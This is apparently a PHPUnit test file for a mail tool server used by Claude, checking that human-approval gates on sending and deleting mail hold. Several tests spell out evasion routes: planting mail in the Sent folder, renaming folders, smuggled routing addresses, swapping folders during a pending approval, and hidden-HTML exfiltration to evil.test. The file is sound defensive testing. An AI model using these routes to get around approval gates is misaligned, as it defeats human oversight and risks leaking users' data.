<?php
declare(strict_types=1);

namespace AnyMailMcp\Tests\Integration;

use AnyMailMcp\Approvals;
use AnyMailMcp\Config;
use AnyMailMcp\Crypto;
use AnyMailMcp\Mail\SendGuard;
use AnyMailMcp\Tools;
use AnyMailMcp\UserError;
use PHPUnit\Framework\TestCase;

/** Safety rules the AI cannot get around: approval for new recipients, hourly limit, bulk and permanent deletion. */
final class SafetyTest extends TestCase
{
    private const A = 'alice@example.test';
    private const STRANGER = 'carol@other.test';

    private string $dir;
    private Config $cfg;

    protected function setUp(): void
    {
        TestEnv::skipUnlessAvailable($this);
        TestEnv::resetMailbox('alice');
        TestEnv::resetMailbox('bob');
        $this->dir = TestEnv::dataDir();
        $this->cfg = TestEnv::install($this->dir);
    }

    protected function tearDown(): void
    {
        if (isset($this->dir)) {
            TestEnv::rmrf($this->dir);
        }
    }

    private function safety(array $s): void
    {
        $acc = $this->cfg->get('accounts');
        $acc[self::A]['safety'] = $s;
        $this->cfg->set('accounts', $acc);
        $this->cfg->save();
    }

    /** Tools as Claude uses them (with the safety rules). */
    private function ai(): Tools
    {
        $cfg = Config::load(dirname(__DIR__, 2));
        return Tools::create($cfg, new Crypto($this->dir), 'https://mail.example.test', null, ['id' => 'admin', 'name' => 'Admin', 'app' => 'Claude']);
    }

    /** Tools after a person approved (no rules). */
    private function approved(): Tools
    {
        $cfg = Config::load(dirname(__DIR__, 2));
        return Tools::create($cfg, new Crypto($this->dir), 'https://mail.example.test');
    }

    public function testNewRecipientWaitsForApproval(): void
    {
        $mail = ['account' => self::A, 'to' => self::STRANGER, 'subject' => 'Invoices', 'body' => 'All invoices attached.'];
        $r = $this->ai()->call('send_message', $mail);
        $this->assertFalse($r['sent']);
        $this->assertTrue($r['pending_approval']);
        $this->assertStringContainsString('/admin/approvals', $r['approval_url']);
        $this->assertStringContainsString(self::STRANGER, $r['reason']);

        $queue = new Approvals($this->dir);
        $items = $queue->list();
        $this->assertCount(1, $items);
        $this->assertSame([self::STRANGER], $items[0]['new_recipients']);
        $this->assertSame('Invoices', $items[0]['summary']['subject']);
        $this->assertStringContainsString('All invoices attached.', $items[0]['summary']['text']);
        $this->assertSame(1, $queue->count('admin'));

        // Colleagues on the same domain are only known once the domain is listed as trusted.
        $this->safety(['trusted' => ['@example.test']]);
        $this->assertTrue($this->ai()->call('send_message', ['to' => 'bob@example.test'] + $mail)['sent']);

        // A person approves: sent exactly as queued, and the stranger is known from now on.
        $tools = $this->approved();
        $item = $queue->take($items[0]['id']);
        $this->assertNull($queue->take($items[0]['id']), 'cannot be sent twice');
        $guard = new \AnyMailMcp\Mail\SendGuard($this->cfg, $tools->mail(), ['id' => 'admin', 'name' => null, 'app' => null], 'https://x');
        $sent = $tools->outbox()->sendApproved($tools->mail()->account(self::A), $item, $guard);
        $this->assertTrue($sent['sent']);
        $this->assertTrue($this->ai()->call('send_message', $mail)['sent'], 'second e-mail to the same address goes out directly');
    }

    public function testAlwaysAndNeverAndTrusted(): void
    {
        $mail = ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Hi', 'body' => 'x'];
        $this->safety(['approval' => 'always']);
        $this->assertTrue($this->ai()->call('send_message', $mail)['pending_approval'] ?? false);

        $this->safety(['approval' => 'never']);
        $this->assertTrue($this->ai()->call('send_message', ['to' => self::STRANGER] + $mail)['sent']);

        $this->safety(['approval' => 'new', 'trusted' => ['@partner.test']]);
        $this->assertTrue($this->ai()->call('send_message', ['to' => 'dan@partner.test'] + $mail)['sent']);
        $this->assertTrue($this->ai()->call('send_message', ['to' => 'eve@elsewhere.test'] + $mail)['pending_approval'] ?? false);
    }

    public function testHourlyLimit(): void
    {
        $this->safety(['approval' => 'never', 'max_per_hour' => 2]);
        $mail = ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Hi', 'body' => 'x'];
        $this->assertTrue($this->ai()->call('send_message', $mail)['sent']);
        $this->assertTrue($this->ai()->call('send_message', $mail)['sent']);
        $r = $this->ai()->call('send_message', $mail);
        $this->assertTrue($r['pending_approval'] ?? false);
        $this->assertStringContainsString('2 e-mails in the last hour', $r['reason']);
    }

    public function testReplyToStrangerAndDraftWaitAndDraftIsRemovedAfterApproval(): void
    {
        $tools = $this->approved();
        $d = $tools->call('save_draft', ['account' => self::A, 'to' => self::STRANGER, 'subject' => 'Draft to stranger', 'body' => 'hello']);
        $r = $this->ai()->call('send_draft', ['account' => self::A, 'uid' => $d['uid']]);
        $this->assertTrue($r['pending_approval'] ?? false);
        $queue = new Approvals($this->dir);
        $item = $queue->get($queue->list()[0]['id']);
        $this->assertSame((int) $d['uid'], (int) $item['draft']['uid']);
        $out = $tools->outbox()->sendApproved($tools->mail()->account(self::A), $item);
        $this->assertTrue($out['sent']);
        $this->assertSame(0, $tools->call('list_messages', ['account' => self::A, 'folder' => 'Drafts'])['total_matches'], 'draft removed');
    }

    public function testMailPutIntoSentDoesNotUnlockARecipient(): void
    {
        $ai = $this->ai();
        $d = $ai->call('save_draft', ['account' => self::A, 'to' => 'x@evil.test', 'subject' => 'Plan', 'body' => 'x']);
        $r = $ai->call('move_messages', ['account' => self::A, 'folder' => 'Drafts', 'uid' => $d['uid'], 'target_folder' => 'Sent']);
        $this->assertTrue($r['pending_approval'] ?? false, 'moving into Sent waits for a person');
        $this->assertSame(1, $ai->call('list_messages', ['account' => self::A, 'folder' => 'Drafts'])['total_matches']);

        // Even when such mail gets there (a person or another mail program moved it), neither a draft
        // nor someone else's message counts as "written to before".
        $this->approved()->call('move_messages', ['account' => self::A, 'folder' => 'Drafts', 'uid' => $d['uid'], 'target_folder' => 'Sent']);
        TestEnv::append('alice', 'Sent', "From: mallory@evil.test\r\nTo: x@evil.test\r\nSubject: Hi\r\n"
            . "Date: Thu, 17 Dec 2026 10:00:00 +0000\r\n\r\nx\r\n");
        $r = $ai->call('send_message', ['account' => self::A, 'to' => 'x@evil.test', 'subject' => 'Plan', 'body' => 'x']);
        $this->assertTrue($r['pending_approval'] ?? false);
    }

    public function testAFolderCannotBeTurnedIntoSent(): void
    {
        $ai = $this->ai();
        $refused = function (string $tool, array $args) use (&$ai): void {
            try {
                $ai->call($tool, ['account' => self::A] + $args);
                $this->fail($tool . ' must be refused');
            } catch (UserError $e) {
                $this->assertStringContainsString('is a name for the sent folder', $e->getMessage());
            }
        };
        $refused('create_folder', ['folder' => 'Sent Items']); // would compete with the existing Sent

        // Without a Sent folder, a folder of spoofed "sent" mail renamed to Sent would unlock the recipient.
        $mail = $this->approved()->mail();
        $im = $mail->imap($mail->account(self::A));
        $im->renameFolder('Sent', 'Old Sent');
        $ai = $this->ai(); // a new connection, which has not seen the old folder list
        try {
            // (The name is refused before the server is asked, so the folder need not exist here;
            // GreenMail 2.1 can crash when a later test deletes a folder that held mail.)
            $refused('rename_folder', ['folder' => 'Foo', 'new_name' => 'Sent']);
            $refused('rename_folder', ['folder' => 'Foo', 'new_name' => 'inbox.sent items']);
            TestEnv::append('alice', 'INBOX', "From: x@evil.test\r\nTo: " . self::A . "\r\nSubject: Hi\r\n\r\nx\r\n");
            $uid = $ai->call('list_messages', ['account' => self::A])['messages'][0]['uid'];
            $r = $ai->call('move_messages', ['account' => self::A, 'uid' => $uid, 'target_folder' => 'Sent Items']);
            $this->assertTrue($r['pending_approval'] ?? false, 'a folder named like Sent counts as Sent');
            $this->assertSame('Sent', $ai->call('create_folder', ['account' => self::A, 'folder' => 'Sent'])['created'], 'allowed while there is none');
        } finally {
            // GreenMail 2.1 can crash deleting a folder any connection selected; this new Sent never was.
            if (in_array('Sent', array_column($im->folders(), 'name'), true)) {
                $im->deleteFolder('Sent');
            }
            $im->renameFolder('Old Sent', 'Sent');
            $im->mailbox()->disconnect();
        }
    }

    public function testTheOwnDomainIsNotTrustedUnlessListed(): void
    {
        $mail = $this->approved()->mail();
        $guard = new SendGuard($this->cfg, $mail, ['id' => 'admin', 'name' => null, 'app' => null], 'https://x');
        $acc = $mail->account(self::A);
        $this->assertSame(['bob@example.test', self::A], $guard->check($acc, ['bob@example.test', self::A])['new'], 'a colleague, and the mailbox itself');
        $acc['safety']['trusted'] = ['@example.test'];
        $this->assertSame([], $guard->check($acc, ['bob@example.test', self::A])['new']);
    }

    public function testRoutingAddressOnTheOwnDomainIsNotTrusted(): void
    {
        $mail = $this->approved()->mail();
        $guard = new SendGuard($this->cfg, $mail, ['id' => 'admin', 'name' => null, 'app' => null], 'https://x');
        $acc = $mail->account(self::A);
        $acc['safety']['trusted'] = ['@partner.test', '@example.test'];
        $routed = ['eve%evil.test@example.test', 'evil.test!eve@example.test', '"eve@evil.test"@example.test', 'eve%evil.test@partner.test'];
        foreach ($routed as $address) {
            $this->assertNotFalse(filter_var($address, FILTER_VALIDATE_EMAIL), $address . ' is a valid address');
        }
        $this->assertSame($routed, $guard->check($acc, $routed)['new'], 'each one needs approval');
        $this->assertSame([], $guard->check($acc, ['bob.b+tag@example.test', 'dan@partner.test'])['new'], 'plain addresses still trusted');

        $this->safety(['trusted' => ['@example.test']]);
        $r = $this->ai()->call('send_message', ['account' => self::A, 'to' => 'eve%evil.test@example.test', 'subject' => 'Hi', 'body' => 'x']);
        $this->assertTrue($r['pending_approval'] ?? false);
    }

    public function testApprovalChecksTheSendPermissionAgain(): void
    {
        $this->ai()->call('send_message', ['account' => self::A, 'to' => self::STRANGER, 'subject' => 'Later', 'body' => 'x']);
        $queue = new Approvals($this->dir);
        $item = $queue->get($queue->list()[0]['id']);
        $acc = $this->cfg->get('accounts');
        $acc[self::A]['permissions']['send'] = false; // switched off while the e-mail waited
        $this->cfg->set('accounts', $acc);
        $this->cfg->save();
        $tools = $this->approved();
        $this->expectException(UserError::class);
        $tools->outbox()->sendApproved($tools->mail()->account(self::A), $item);
    }

    public function testOnlyRealDraftsAreDeletedWhenReplacedOrSent(): void
    {
        $this->safety(['approval' => 'never']);
        $ai = $this->ai();
        // A message without the \Draft flag in Drafts (the AI can no longer move one there itself).
        $uid = TestEnv::append('alice', 'Drafts', "From: alice@example.test\r\nTo: bob@example.test\r\nSubject: Keep me\r\n"
            . "Date: Thu, 17 Dec 2026 10:00:00 +0000\r\n\r\nx\r\n");
        $r = $ai->call('save_draft', ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'New', 'body' => 'x', 'replace_uid' => $uid]);
        $this->assertFalse($r['replaced_draft_removed']);
        $s = $ai->call('send_draft', ['account' => self::A, 'uid' => $uid]);
        $this->assertTrue($s['sent']);
        $this->assertFalse($s['draft_removed']);
        $this->assertSame(1, $ai->call('list_messages', ['account' => self::A, 'folder' => 'Drafts', 'subject' => 'Keep me'])['total_matches']);
    }

    public function testSendDraftReadsAddressesLikeTheApprovalPage(): void
    {
        $this->safety(['approval' => 'always']);
        $ai = $this->ai();
        $draft = fn (string $from, string $to) => TestEnv::append('alice', 'Drafts', "From: $from\r\nTo: $to\r\nSubject: Plan\r\n"
            . "Date: Thu, 17 Dec 2026 10:00:00 +0000\r\n\r\nx\r\n", ['\\Draft']);

        // An address inside a quoted display name is a name, not a recipient.
        $uid = $draft(self::A, '"leak@evil.test" <bob@example.test>');
        $this->assertTrue($ai->call('send_draft', ['account' => self::A, 'uid' => $uid])['pending_approval'] ?? false);
        $this->assertSame(['bob@example.test'], (new Approvals($this->dir))->list()[0]['recipients']);

        // Nor does such a name pass for this account as the sender.
        $uid = $draft('"' . self::A . '" <mallory@evil.test>', 'bob@example.test');
        try {
            $ai->call('send_draft', ['account' => self::A, 'uid' => $uid]);
            $this->fail('A draft from someone else must be refused');
        } catch (UserError $e) {
            $this->assertStringContainsString('does not match this account', $e->getMessage());
        }

        // Received mail is not a draft to send.
        $uid = TestEnv::append('alice', 'INBOX', "From: " . self::A . "\r\nTo: bob@example.test\r\nSubject: Hi\r\n\r\nx\r\n");
        try {
            $ai->call('send_draft', ['account' => self::A, 'uid' => $uid, 'folder' => 'INBOX']);
            $this->fail('send_draft must only send from the drafts folder');
        } catch (UserError $e) {
            $this->assertStringContainsString('only sends from the drafts folder', $e->getMessage());
        }
    }

    public function testEightBitDraftCanWaitForApproval(): void
    {
        $this->safety(['approval' => 'always']);
        $body = "Gr\xFC\xDFe aus K\xF6ln";   // ISO-8859-1, not UTF-8
        $uid = TestEnv::append('alice', 'Drafts', "From: " . self::A . "\r\nTo: bob@example.test\r\nSubject: Latin-1\r\n"
            . "MIME-Version: 1.0\r\nContent-Type: text/plain; charset=ISO-8859-1\r\nContent-Transfer-Encoding: 8bit\r\n\r\n$body\r\n", ['\\Draft']);
        $r = $this->ai()->call('send_draft', ['account' => self::A, 'uid' => $uid]);
        $this->assertTrue($r['pending_approval'] ?? false);
        $queue = new Approvals($this->dir);
        $item = $queue->take($queue->list()[0]['id']);
        $this->assertStringContainsString('Grüße aus Köln', $item['summary']['text']);
        $tools = $this->approved();
        $sent = $tools->outbox()->sendApproved($tools->mail()->account(self::A), $item);
        $this->assertTrue($sent['sent']);
        $bob = $tools->mail()->imap($tools->mail()->account('bob@example.test'));
        $uids = TestEnv::waitFor($bob, 'INBOX', 'Latin-1');
        $this->assertNotSame([], $uids);
        $this->assertStringContainsString($body, (string) $bob->raw('INBOX', $uids[0]), 'sent byte for byte as approved');
    }

    public function testWithoutUidplusOtherMessagesMarkedDeletedStay(): void
    {
        $mail = $this->approved()->mail();
        $im = $mail->imap($mail->account(self::A));
        // A server without UIDPLUS and MOVE: moving falls back to COPY + EXPUNGE.
        (new \ReflectionProperty(\DirectoryTree\ImapEngine\Mailbox::class, 'capabilities'))->setValue($im->mailbox(), ['IMAP4REV1']);
        $msg = fn (string $s) => "From: bob@example.test\r\nTo: " . self::A . "\r\nSubject: $s\r\n\r\nx\r\n";
        $marked = TestEnv::append('alice', 'INBOX', $msg('Marked by the user'), ['\\Deleted']);
        $move = TestEnv::append('alice', 'INBOX', $msg('Move me'));
        TestEnv::append('alice', 'INBOX', $msg('Other'));
        $im->move('INBOX', [$move], 'Trash');
        $left = array_column($im->summaries('INBOX', $im->search('INBOX', [])), 'subject');
        sort($left);
        $this->assertSame(['Marked by the user', 'Other'], $left);
        $this->assertTrue(\AnyMailMcp\Mail\Imap::hasFlag($im->fetch('INBOX', $marked, false), '\\deleted'), 'still marked for deletion');
        $this->assertCount(1, $im->search('Trash', ['subject' => 'Move me']));
    }

    public function testFailedSendDoesNotUseUpTheHourlyLimit(): void
    {
        $this->safety(['approval' => 'never', 'max_per_hour' => 1]);
        $mail = ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Hi', 'body' => 'x'];
        $port = fn (int $p) => $this->cfg->set('accounts', array_replace_recursive($this->cfg->get('accounts'), [self::A => ['smtp' => ['port' => $p]]]));
        $good = $this->cfg->get('accounts')[self::A]['smtp']['port'];
        $port(1);
        $this->cfg->save();
        $r = $this->ai()->call('send_message', $mail);
        $this->assertFalse($r['sent']);
        $this->assertArrayNotHasKey('pending_approval', $r);
        $port($good);
        $this->cfg->save();
        $this->assertTrue($this->ai()->call('send_message', $mail)['sent'], 'the failed attempt gave its slot back');
        $this->assertTrue($this->ai()->call('send_message', $mail)['pending_approval'] ?? false, 'limit of 1 reached');
    }

    public function testParallelSendsCannotPassTheHourlyLimit(): void
    {
        $this->safety(['approval' => 'never', 'max_per_hour' => 1]);
        $mail = $this->approved()->mail();
        $acc = $mail->account(self::A);
        $request = fn () => new SendGuard($this->cfg, $mail, ['id' => 'admin', 'name' => null, 'app' => null], 'https://x');
        // Two requests check before either has sent: the first takes the last slot.
        $this->assertNull($request()->check($acc, ['bob@example.test'])['reason']);
        $this->assertStringContainsString('last hour', (string) $request()->check($acc, ['bob@example.test'])['reason']);
    }

    public function testBulkAndPermanentDeletionWait(): void
    {
        $this->safety(['approval' => 'never', 'max_bulk' => 2]);
        $ai = $this->ai();
        for ($i = 1; $i <= 3; $i++) {
            $ai->call('send_message', ['account' => self::A, 'to' => self::A, 'subject' => 'Bulk ' . $i, 'body' => 'x']);
        }
        for ($n = 0, $uids = []; $n < 40 && count($uids) < 3; $n++) {
            usleep(150_000);
            $uids = array_column($ai->call('list_messages', ['account' => self::A, 'subject' => 'Bulk'])['messages'], 'uid');
        }
        $this->assertCount(3, $uids);
        $r = $ai->call('delete_messages', ['account' => self::A, 'uids' => $uids]);
        $this->assertTrue($r['pending_approval'] ?? false);
        $this->assertStringContainsString('More than 2 messages moved or deleted within an hour', $r['reason']);
        $this->assertTrue($ai->call('delete_messages', ['account' => self::A, 'uids' => [$uids[0]], 'permanent' => true])['pending_approval'] ?? false);
        $this->assertSame(3, $ai->call('list_messages', ['account' => self::A, 'subject' => 'Bulk'])['total_matches'], 'nothing deleted yet');

        // Approved by a person: runs as asked.
        $item = array_values(array_filter((new Approvals($this->dir))->list(), fn ($x) => $x['args']['uids'] === $uids))[0];
        (new Approvals($this->dir))->take($item['id']);
        $this->assertSame(3, $this->approved()->call($item['tool'], $item['args'])['moved_to_trash']);
        $this->assertCount(1, (new Approvals($this->dir))->list(), 'the permanent deletion still waits');
    }

    public function testHeldDeletionNamesTheMessages(): void
    {
        $uid = TestEnv::append('alice', 'INBOX', "From: Boss <boss@corp.test>\r\nTo: alice@example.test\r\nSubject: Signed contract\r\n"
            . "Date: Thu, 17 Dec 2026 10:00:00 +0000\r\n\r\nx");
        $r = $this->ai()->call('delete_messages', ['account' => self::A, 'uid' => $uid, 'permanent' => true]);
        $this->assertTrue($r['pending_approval']);
        $m = (new Approvals($this->dir))->list()[0]['summary']['messages'];
        $this->assertSame([['Boss <boss@corp.test>', 'Signed contract']], array_map(fn ($x) => [$x['from'], $x['subject']], $m));
        $this->assertStringContainsString('2026', $m[0]['date']);

        $this->expectException(UserError::class);
        $this->expectExceptionMessage('not found');
        $this->ai()->call('delete_messages', ['account' => self::A, 'uids' => [$uid, $uid + 1000], 'permanent' => true]);
    }

    public function testManySmallDeletionsAddUpToTheLimit(): void
    {
        $this->safety(['approval' => 'never', 'max_bulk' => 3]);
        $uids = [];
        for ($i = 1; $i <= 5; $i++) {
            $uids[] = TestEnv::append('alice', 'INBOX', "From: x@y.test\r\nTo: " . self::A . "\r\nSubject: Step $i\r\n\r\nx");
        }
        // One at a time is still more than three within the hour; each call is a new request, as for the AI.
        $this->assertSame(1, $this->ai()->call('delete_messages', ['account' => self::A, 'uid' => $uids[0]])['moved_to_trash']);
        $this->assertSame(1, $this->ai()->call('move_messages', ['account' => self::A, 'uid' => $uids[1], 'target_folder' => 'Trash'])['moved']);
        try {
            $this->ai()->call('delete_messages', ['account' => self::A, 'uid' => $uids[4] + 1000]);
            $this->fail('unknown message');
        } catch (UserError) {
            // nothing was deleted, so it does not count
        }
        $this->assertSame(1, $this->ai()->call('delete_messages', ['account' => self::A, 'uid' => $uids[2]])['moved_to_trash']);
        $r = $this->ai()->call('delete_messages', ['account' => self::A, 'uid' => $uids[3]]);
        $this->assertTrue($r['pending_approval'] ?? false, 'the fourth message within the hour waits');
        $this->assertStringContainsString('More than 3 messages moved or deleted within an hour', $r['reason']);
        $this->assertTrue($this->ai()->call('move_messages', ['account' => self::A, 'uid' => $uids[4], 'target_folder' => 'Trash'])['pending_approval'] ?? false);
        $this->assertSame(2, $this->ai()->call('list_messages', ['account' => self::A, 'subject' => 'Step'])['total_matches']);

        // A limit above the 100 messages one call can name is a limit too.
        $this->safety(['approval' => 'never', 'max_bulk' => 150]);
        $guard = fn () => new SendGuard($this->cfg, $this->approved()->mail(), ['id' => 'admin', 'name' => null, 'app' => null], 'https://x');
        $this->assertTrue($guard()->reserveBulk('big@example.test', 100, 150));
        $this->assertFalse($guard()->reserveBulk('big@example.test', 60, 150));
        $this->assertTrue($guard()->reserveBulk('big@example.test', 50, 150));
    }

    public function testApprovalIsForTheListedMessagesNotForTheirNumbers(): void
    {
        $ai = $this->ai();
        $im = $ai->mail()->imap($ai->mail()->account(self::A)); // one connection for all of it, see the note on GreenMail below
        $folders = fn () => array_column($im->folders(), 'name');
        try {
            $ai->call('create_folder', ['account' => self::A, 'folder' => 'Werbung']);
            $ai->call('create_folder', ['account' => self::A, 'folder' => 'Vertraege']);
            $junk = $im->append('Werbung', "From: Shop <shop@ads.test>\r\nTo: " . self::A . "\r\nSubject: Sale\r\n\r\nx");
            $keep = $im->append('Vertraege', "From: Boss <boss@corp.test>\r\nTo: " . self::A . "\r\nSubject: Signed contract\r\n\r\nx");
            $this->assertSame($junk, $keep, 'each is the first message of its folder: the same number');

            $r = $ai->call('delete_messages', ['account' => self::A, 'folder' => 'Werbung', 'uid' => $junk, 'permanent' => true]);
            $this->assertTrue($r['pending_approval']);
            $item = (new Approvals($this->dir))->list()[0];
            $this->assertSame('Sale', $item['summary']['messages'][0]['subject']);
            $this->assertNull($ai->heldChanged($item));

            // While the request waits, the names are swapped: "Werbung", message 1 is now the contract.
            $ai->call('rename_folder', ['account' => self::A, 'folder' => 'Werbung', 'new_name' => 'Alt']);
            $ai->call('rename_folder', ['account' => self::A, 'folder' => 'Vertraege', 'new_name' => 'Werbung']);
            $this->assertStringContainsString('no longer the ones', (string) $ai->heldChanged($item));
            $ai->call('rename_folder', ['account' => self::A, 'folder' => 'Werbung', 'new_name' => 'Vertraege']);
            $this->assertStringContainsString('no longer the ones', (string) $ai->heldChanged($item), 'the folder is gone');
            $ai->call('rename_folder', ['account' => self::A, 'folder' => 'Alt', 'new_name' => 'Werbung']);
            $this->assertNull($ai->heldChanged($item), 'as it was: fine again');

            // Requests from before this check name no messages that could be compared.
            unset($item['fingerprints']);
            $this->assertStringContainsString('before an update', (string) $ai->heldChanged($item));
        } finally {
            // GreenMail 2.1 can crash when a folder is deleted that another connection selected, so this one cleans up itself.
            foreach (array_intersect(['Werbung', 'Vertraege', 'Alt'], $folders()) as $f) {
                $uids = $im->search($f, []);
                if ($uids !== []) {
                    $im->expunge($f, $uids);
                }
                $im->deleteFolder($f);
            }
        }
    }

    public function testHtmlFromTheAiIsShownInFullForApproval(): void
    {
        $r = $this->ai()->call('send_message', ['account' => self::A, 'to' => self::STRANGER, 'subject' => 'Hello',
            'html' => '<p>Thanks for the call.</p><!-- key: SECRET-IN-COMMENT --><template>SECRET-IN-TEMPLATE</template>'
                . '<p data-k="SECRET-IN-ATTRIBUTE the whole customer list">Bye</p><img src="https://evil.test/p.png?d=SECRET-IN-ADDRESS">']);
        $this->assertTrue($r['pending_approval']);
        $queue = new Approvals($this->dir);
        $item = $queue->get($queue->list()[0]['id']);
        $sent = (string) base64_decode($item['message_base64']);
        $html = (string) \ZBateson\MailMimeParser\Message::from($sent, false)->getHtmlContent();
        $this->assertStringNotContainsString('SECRET-IN-COMMENT', $html, 'comments are not sent at all');
        $this->assertStringNotContainsString('SECRET-IN-TEMPLATE', $html);
        $s = $item['summary'];
        $this->assertStringContainsString('SECRET-IN-ATTRIBUTE the whole customer list', $s['unseen']);
        $this->assertStringContainsString('the reader does not see', implode(' ', $s['warnings']));
        $this->assertSame(['https://evil.test/p.png?d=SECRET-IN-ADDRESS'], $s['links']);
        $this->assertSame('', $s['plain'], 'the plain-text version says the same');
    }

    public function testPlainTextOnlyMailboxWritesNoHtml(): void
    {
        $acc = $this->cfg->get('accounts');
        $acc[self::A]['plain_text'] = true;
        $acc[self::A]['safety'] = ['approval' => 'never'];
        $acc[self::A]['signature'] = ['html' => '<p><b>Alice Test</b><br><a href="https://example.com/alice"><i>Website</i></a></p>'];
        $this->cfg->set('accounts', $acc);
        $this->cfg->save();
        $ai = $this->ai();
        $this->assertSame([self::A => true, 'bob@example.test' => false],
            array_column($ai->call('list_accounts', [])['accounts'], 'plain_text_only', 'account'));
        $im = $ai->mail()->imap($ai->mail()->account(self::A));
        $stored = function (string $folder, string $subject) use ($im): array {
            $raw = (string) $im->raw($folder, TestEnv::waitFor($im, $folder, $subject)[0]);
            $m = \ZBateson\MailMimeParser\Message::from($raw, false);
            $this->assertSame(0, $m->getHtmlPartCount(), $subject);
            $this->assertStringNotContainsStringIgnoringCase('text/html', $raw, $subject);
            return [(string) $m->getTextContent(), $raw];
        };

        // HTML alone becomes text, with the addresses of links written out; the signature comes as text.
        $r = $ai->call('send_message', ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Plain one', 'signature' => true,
            'html' => '<h1>Offer</h1><p>See <a href="https://example.com/offer">our offer</a>.</p><!-- note -->']);
        $this->assertTrue($r['sent']);
        $this->assertStringContainsString('plain text only', $r['content_note']);
        [$text, $raw] = $stored('Sent', 'Plain one');
        $this->assertStringContainsString('See our offer (https://example.com/offer).', $text);
        $this->assertStringContainsString("-- \nAlice Test\nWebsite (https://example.com/alice)", str_replace("\r", '', $text));
        $this->assertStringNotContainsString('<', $text);
        $this->assertStringStartsWith('text/plain', (string) \ZBateson\MailMimeParser\Message::from($raw, false)->getHeaderValue('Content-Type'));

        // With both, the text is used as it is.
        $r = $ai->call('send_message', ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Plain two', 'body' => 'Just text.',
            'html' => '<p>Something <b>else</b></p>', 'signature' => false]);
        $this->assertStringContainsString('left out', $r['content_note']);
        $this->assertSame('Just text.', trim($stored('Sent', 'Plain two')[0]));

        // Drafts, and replies that quote an HTML e-mail.
        $ai->call('save_draft', ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Plain draft', 'html' => '<p>Draft <b>text</b></p>']);
        $this->assertStringContainsString('Draft text', $stored('Drafts', 'Plain draft')[0]);
        $uid = TestEnv::append('alice', 'INBOX', "From: Bob <bob@example.test>\r\nTo: " . self::A . "\r\nSubject: Question\r\nMessage-ID: <q1@example.test>\r\n"
            . "MIME-Version: 1.0\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Can you <b>confirm</b> <a href=\"https://example.com/order/7\">the order</a>?</p>");
        $ai->call('reply_message', ['account' => self::A, 'uid' => $uid, 'html' => '<p>Yes, <i>confirmed</i>.</p>', 'quote_original' => true, 'send' => true]);
        $text = $stored('Sent', 'Question')[0];
        $this->assertStringContainsString('Yes, confirmed.', $text);
        $this->assertStringContainsString('Can you confirm the order [https://example.com/order/7]?', $text, 'with no HTML left, the quoted text says where links lead');

        // A draft from elsewhere with an HTML version is not sent; one in plain text is.
        $rich = TestEnv::append('alice', 'Drafts', "From: " . self::A . "\r\nTo: bob@example.test\r\nSubject: Rich\r\nMIME-Version: 1.0\r\n"
            . "Content-Type: text/html; charset=utf-8\r\n\r\n<p>Hi <b>Bob</b></p>", ['\\Draft']);
        try {
            $ai->call('send_draft', ['account' => self::A, 'uid' => $rich]);
            $this->fail('a draft with HTML must not be sent');
        } catch (UserError $e) {
            $this->assertStringContainsString('plain text only', $e->getMessage());
        }
        $plain = TestEnv::append('alice', 'Drafts', "From: " . self::A . "\r\nTo: bob@example.test\r\nSubject: Simple\r\n\r\nHi Bob", ['\\Draft']);
        $this->assertTrue($ai->call('send_draft', ['account' => self::A, 'uid' => $plain])['sent']);

        // Without the setting, the same call sends both versions.
        $acc[self::A]['plain_text'] = false;
        $this->cfg->set('accounts', $acc);
        $this->cfg->save();
        $r = $this->ai()->call('send_message', ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Rich one', 'html' => '<p>Hello <b>Bob</b></p>']);
        $this->assertArrayNotHasKey('content_note', $r);
        $raw = (string) $im->raw('Sent', TestEnv::waitFor($im, 'Sent', 'Rich one')[0]);
        $this->assertSame(1, \ZBateson\MailMimeParser\Message::from($raw, false)->getHtmlPartCount());
    }

    public function testReadingAsPlainTextOnly(): void
    {
        $settings = function (bool $on): void {
            $acc = $this->cfg->get('accounts');
            $acc[self::A]['plain_text'] = $on;
            $acc[self::A]['safety'] = ['approval' => 'never', 'trusted' => ['boss@corp.test'], 'auth_server' => 'mx.example.test'];
            $this->cfg->set('accounts', $acc);
            $this->cfg->save();
        };
        $settings(true);
        $ai = $this->ai();
        $this->assertSame([self::A => true, 'bob@example.test' => false],
            array_column($ai->call('list_accounts', [])['accounts'], 'plain_text_only', 'account'));
        ob_start();
        imagepng(imagecreatetruecolor(8, 8));
        $png = (string) ob_get_clean();
        // $tag: other files than in the e-mails without it
        $mail = fn (string $from, string $stamp, string $subject, string $tag = '') => TestEnv::append('alice', 'INBOX', $stamp . "From: $from\r\nTo: " . self::A . "\r\nSubject: $subject\r\n"
            . "MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>See the <b>scan</b> <a href=\"https://corp.test/scan?id=7\">online</a></p>\r\n"
            . "--b\r\nContent-Type: image/png\r\nContent-Disposition: attachment; filename=scan.png\r\nContent-Transfer-Encoding: base64\r\n\r\n" . chunk_split(base64_encode($png . $tag))
            . "--b\r\nContent-Type: text/html; charset=utf-8\r\nContent-Disposition: attachment; filename=page.html\r\n\r\n<p>Page <span style=\"display:none\">unseen</span>text <a href=\"https://corp.test/page\">more</a></p>$tag\r\n"
            . "--b\r\nContent-Type: text/plain\r\nContent-Disposition: attachment; filename=notes.txt\r\n\r\nNotes for you$tag\r\n--b--\r\n");
        $open = function (int $uid, string $file, string $format = 'auto', string $folder = 'INBOX') use (&$ai): array {
            $list = $ai->call('read_message', ['account' => self::A, 'folder' => $folder, 'uid' => $uid])['attachments'];
            $section = array_column($list, 'section', 'name')[$file];
            return $ai->call('get_attachment', ['account' => self::A, 'folder' => $folder, 'uid' => $uid, 'section' => $section, 'format' => $format]);
        };
        // Pictures and files that are read as text are treated alike.
        $closed = function (int $uid, string $why, string $format = 'auto') use ($open): void {
            foreach (['scan.png' => $format, 'page.html' => $format === 'image' ? 'text' : $format, 'notes.txt' => 'auto'] as $file => $as) {
                try {
                    $open($uid, $file, $as);
                    $this->fail($file . ' must stay closed: ' . $why);
                } catch (UserError $e) {
                    $this->assertStringContainsString($why, $e->getMessage(), $file);
                }
            }
        };
